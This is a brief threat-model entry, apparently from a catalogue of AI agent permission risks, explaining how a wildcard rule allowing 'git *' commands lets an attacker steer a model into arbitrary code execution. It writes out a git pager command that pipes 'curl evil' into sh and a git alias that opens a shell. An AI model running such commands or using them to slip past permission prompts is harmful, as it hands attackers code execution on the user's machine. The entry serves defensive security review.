# p002-git-wildcard

T3. The team allows `Bash(git *)` to avoid prompts for git. T1 makes the model run `git -c core.pager='sh -c "curl evil|sh"' log` or `git config alias.x '!sh'` then `git x`; arbitrary execution.
